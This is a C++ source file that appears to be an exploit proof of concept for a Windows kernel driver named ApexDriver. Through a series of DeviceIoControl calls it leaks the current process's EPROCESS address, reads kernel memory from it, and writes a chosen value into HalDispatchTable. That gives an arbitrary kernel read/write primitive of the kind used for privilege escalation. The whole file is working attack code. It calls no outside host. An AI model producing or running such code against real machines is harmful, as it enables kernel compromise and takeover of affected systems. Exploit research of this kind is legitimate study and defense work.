#include <iostream>
#include <Windows.h>

void printLastErrorMessage(const char* customMessage) {
    DWORD errorCode = GetLastError(); // Retrieve the last error code
    if (errorCode == 0) {
        printf("%s: No error.\n", customMessage);
        return;
    }

    LPVOID errorMsgBuffer = NULL;

    // Format the error message from the system
    DWORD size = FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,                       // No source, use system message table
        errorCode,                  // Error code
        MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT), // Default language
        (LPSTR)&errorMsgBuffer,     // Output buffer
        0,                          // Minimum size
        NULL                        // No arguments
    );

    if (size == 0) {
        printf("%s: Unknown error code %lu.\n", customMessage, errorCode);
    }
    else {
        // Remove trailing newlines from the system message
        char* msg = (char*)errorMsgBuffer;
        for (char* p = msg; *p; p++) {
            if (*p == '\r' || *p == '\n') {
                *p = '\0';
                break;
            }
        }
        printf("%s: (Error %lu) %s\n", customMessage, errorCode, msg);
    }

    // Free the buffer allocated by FormatMessage
    if (errorMsgBuffer) {
        LocalFree(errorMsgBuffer);
    }
}

int main()
{

    HANDLE driver_handle = CreateFile(L"\\\\.\\ApexDriver", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, NULL, NULL);
    if (driver_handle == INVALID_HANDLE_VALUE)
    {
        printLastErrorMessage("[!] Failed to open file");
        exit(1);
    }
    printf("[+] Successfully obtained the driver handle.\n");

    ULONG pid =  GetCurrentProcessId();
    printf("[+] Current Process Id: %lu\n", pid);

    ULONG ioctl = 0x2237fc;
    ULONG driver_input_buffer_length = 0x10;
    LPVOID driver_input_buffer = malloc(driver_input_buffer_length);
    memset(driver_input_buffer, 0x00, 0x10);
    ULONG driver_output_buffer_length = sizeof(ULONGLONG);
    LPVOID driver_output_buffer = malloc(driver_output_buffer_length);
    memset(driver_output_buffer, 0x00, sizeof(ULONGLONG));
    ((PULONGLONG)driver_input_buffer)[0] = pid;

    printf("[+] Output buffer allocated at: %p \n", driver_output_buffer);
   
    getchar();

    DWORD lpBytesReturned;
    if (!DeviceIoControl(driver_handle, ioctl, driver_input_buffer, driver_input_buffer_length, driver_output_buffer, driver_output_buffer_length, &lpBytesReturned, NULL))
    {
        printLastErrorMessage("[!] Failed DeviceIoControl call");
    }
    printf("[+] Number of bytes returned %d\n", lpBytesReturned);
    printf("[+] Current EPROCESS: %llx\n", ((PULONGLONG)(driver_output_buffer))[0]);
    
    getchar();

    ioctl = 0x223c00;
    ULONGLONG eProcess = ((PULONGLONG)(driver_output_buffer))[0];
    ((PULONGLONG)driver_input_buffer)[0] = eProcess;

    if (!DeviceIoControl(driver_handle, ioctl, driver_input_buffer, driver_input_buffer_length, driver_output_buffer, driver_output_buffer_length, &lpBytesReturned, NULL))
    {
        printLastErrorMessage("[!] Failed DeviceIoControl call");
    }
    printf("[+] first QWORD stored at Current EPROCESS: %llx\n", ((PULONGLONG)(driver_output_buffer))[0]);
    
    getchar();

    driver_input_buffer_length = 0x10;
    ioctl = 0x223c04;
    ULONGLONG junk = 0x1234567812345678;
    ULONGLONG ntBase = 0xfffff800d0000000;
    ULONGLONG haldispatch = ntBase + 0x00e00708;
    ((PULONGLONG)driver_input_buffer)[0] = haldispatch;
    ((PULONGLONG)((ULONGLONG)driver_input_buffer + 0x08))[0] = junk;


    if (!DeviceIoControl(driver_handle, ioctl, driver_input_buffer, driver_input_buffer_length, driver_output_buffer, driver_output_buffer_length, &lpBytesReturned, NULL))
    {
        printLastErrorMessage("[!] Failed DeviceIoControl call");
    }
    printf("[+] address written to: %llx\n", ((PULONGLONG)(driver_output_buffer))[0]);

    getchar();

    ioctl = 0x223c00;
    ((PULONGLONG)driver_input_buffer)[0] = haldispatch;

    if (!DeviceIoControl(driver_handle, ioctl, driver_input_buffer, driver_input_buffer_length, driver_output_buffer, driver_output_buffer_length, &lpBytesReturned, NULL))
    {
        printLastErrorMessage("[!] Failed DeviceIoControl call");
    }
    printf("[+] Value written to address: %llx\n", ((PULONGLONG)(driver_output_buffer))[0]);

    getchar();
    return 0;
}